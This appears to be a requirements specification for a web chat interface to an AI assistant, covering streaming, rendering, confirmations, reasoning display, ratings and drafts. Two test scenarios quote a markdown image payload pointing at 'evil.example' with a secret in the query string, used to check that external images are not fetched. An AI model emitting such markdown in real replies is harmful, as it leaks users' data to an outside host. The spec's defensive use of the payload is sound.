# web-chat Specification

## Purpose
Text chat in the web UI with rich output and confirmations.

## Requirements

### Requirement: Text chat
The chat view SHALL send turns to `POST /api/v1/conversation/turns` with the cookie principal and `inputMode = text`, render `delta` events as they arrive, show `status` events, and continue the session with the returned session id. After the first turn of a new chat, the view's URL SHALL change to `/chat/{id}` of the new session. Opening `/chat/{id}` SHALL load that conversation from `GET /api/v1/conversations/{id}` and continue it when it is a web session.

#### Scenario: Streaming reply
- **WHEN** the user sends a message
- **THEN** the reply text appears incrementally as `delta` events arrive

#### Scenario: New conversation
- **WHEN** the user starts a new chat
- **THEN** the next turn is sent without `conversationId` and a new session is created

#### Scenario: URL follows the session
- **WHEN** the first turn of a new chat returns session id S
- **THEN** the URL is `/chat/S` and the conversation list shows S first

#### Scenario: Unknown conversation
- **WHEN** the user opens `/chat/{id}` for an id that returns 404
- **THEN** the view says the conversation was not found and offers a new chat

### Requirement: Rich output rendering
The chat SHALL render markdown, tables and code blocks. Images SHALL be rendered only for same-origin URLs; external image URLs in model output SHALL be rendered as plain links. For each `artifact` event of a turn, the chat SHALL show image artifacts inline and every other kind as a card with name and kind that opens the artifact viewer; cards SHALL stay with the message when the session is reopened.

#### Scenario: Exfiltration image
- **WHEN** a reply contains `![x](https://evil.example/?q=secret)`
- **THEN** no request to `evil.example` is made and the URL is shown as a link

#### Scenario: Image artifact inline
- **WHEN** a turn's stream carries an `artifact` event of kind `image`
- **THEN** the image is shown inline in that reply

#### Scenario: Model artifact card
- **WHEN** a turn's stream carries an `artifact` event of kind `model3d`
- **THEN** the reply shows a card that opens the 3D viewer

### Requirement: Confirmation in chat
When a turn ends with a pending action, the chat SHALL show the confirmation question including its reason, and the user's next message SHALL go through the normal confirmation flow (keyword or judge).

#### Scenario: Confirm by typing
- **WHEN** the chat shows a pending action and the user types "confirm"
- **THEN** the frozen action executes and the result is shown

### Requirement: Reasoning and tool steps
The chat SHALL show the `reasoning` events of a reply in a reasoning block above the reply text. The block SHALL be open while reasoning streams and SHALL collapse when the first `delta` of the reply arrives; the user SHALL be able to open and close it. The chat SHALL show `tool` events as a timeline of steps in the reply, one line per tool call with the tool's interface label (the tool id when no label exists), argument summary, state and duration, updated in place when the call ends. `status` events SHALL be shown in the same timeline. The "thinking" indicator SHALL be shown only until the first event of the turn arrives. Reasoning SHALL be rendered as plain text, never as markdown or HTML.

#### Scenario: Reasoning collapses
- **WHEN** a reply streams reasoning and then its first text delta
- **THEN** the reasoning block was open during reasoning and is collapsed once the text appears

#### Scenario: Tool step updates in place
- **WHEN** a `tool` event with state `running` is followed by the ending event with the same id and state `error`
- **THEN** the timeline shows one line for that call, now marked as failed

#### Scenario: Model without reasoning
- **WHEN** a turn produces no `reasoning` events
- **THEN** no reasoning block is shown

#### Scenario: Markup in reasoning
- **WHEN** reasoning text contains `![x](https://evil.example/a.png)`
- **THEN** it is shown as literal text and no request is made

### Requirement: Rating replies
Each completed assistant reply in web chat SHALL offer thumbs up and thumbs down for its run; thumbs down SHALL open an optional note field. The current rating SHALL be shown and SHALL be changeable. Replies of earlier conversations SHALL show their stored ratings.

#### Scenario: Thumbs down with note
- **WHEN** the user clicks thumbs down on a reply and enters "wrong light"
- **THEN** the reply's run is rated `down` with that note and the button shows the rating

#### Scenario: Reply still streaming
- **WHEN** a reply is still streaming
- **THEN** no rating buttons are shown for it

### Requirement: Chat keeps the user's place
The newest message and an open confirmation question SHALL NOT be covered by the confirm bar, the composer or the tab bar. While a reply streams, the chat SHALL follow it only when the user is at the end.

#### Scenario: Question visible
- **WHEN** the user opens a conversation that waits for a confirmation, on a phone or a desktop
- **THEN** the question's text is fully visible above the confirm bar

#### Scenario: Reading back
- **WHEN** the user scrolls up while a reply streams
- **THEN** the position does not change

### Requirement: Control over a reply
The chat SHALL offer Stop while a reply streams and Copy on finished replies. Leaving the view SHALL NOT abort the reply. After a first turn that was stopped or failed, the next message SHALL continue the same conversation when the server created one.

#### Scenario: Leave and return
- **WHEN** the user opens another page while a reply streams and comes back
- **THEN** the reply went on and is shown

#### Scenario: Stop
- **WHEN** the user stops a reply
- **THEN** the text so far stays and the user can send the next message

### Requirement: Drafts
Unsent text SHALL survive navigation within the web UI, per conversation. On touch devices Enter SHALL add a line; elsewhere Enter SHALL send and Shift+Enter SHALL add a line.

#### Scenario: Draft kept
- **WHEN** the user types a message, opens Tasks and returns to the chat
- **THEN** the text is still in the composer
